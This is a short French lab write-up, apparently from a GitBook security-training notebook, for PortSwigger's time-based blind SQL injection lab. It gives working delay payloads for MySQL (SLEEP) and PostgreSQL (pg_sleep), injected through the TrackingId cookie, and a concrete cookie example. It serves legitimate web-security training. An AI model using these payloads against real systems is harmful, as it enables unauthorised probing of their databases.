---
icon: database
---

# Injection SQL aveugle par délais (time-based)

### Blind SQL injection with time delays

{% embed url="https://portswigger.net/web-security/sql-injection/blind/lab-time-delays" %}

**Contexte :** la valeur du cookie `TrackingId` est insérée dans une requête SQL exécutée **synchronement**. La réponse HTTP n’indique pas directement le résultat de la requête, mais on peut provoquer des **délai conditionnels** (sleep) pour déduire des informations (time-based blind SQLi).

#### Payloads fournis (à placer après la partie légitime du cookie, p.ex. `TrackingId=<BASE>' <PAYLOAD> -- -`)

* **MySQL** :

```
' AND SLEEP(10)-- -
```

* **PostgreSQL** :

```
' || pg_sleep(10)-- -
```

> Exemple concret (cookie) :\
> `TrackingId=abc123' AND SLEEP(10)-- -` (MySQL)

<figure><img src="../../.gitbook/assets/{1F29B9D6-1174-4B25-96AD-4470D154115D}.png" alt=""><figcaption></figcaption></figure>
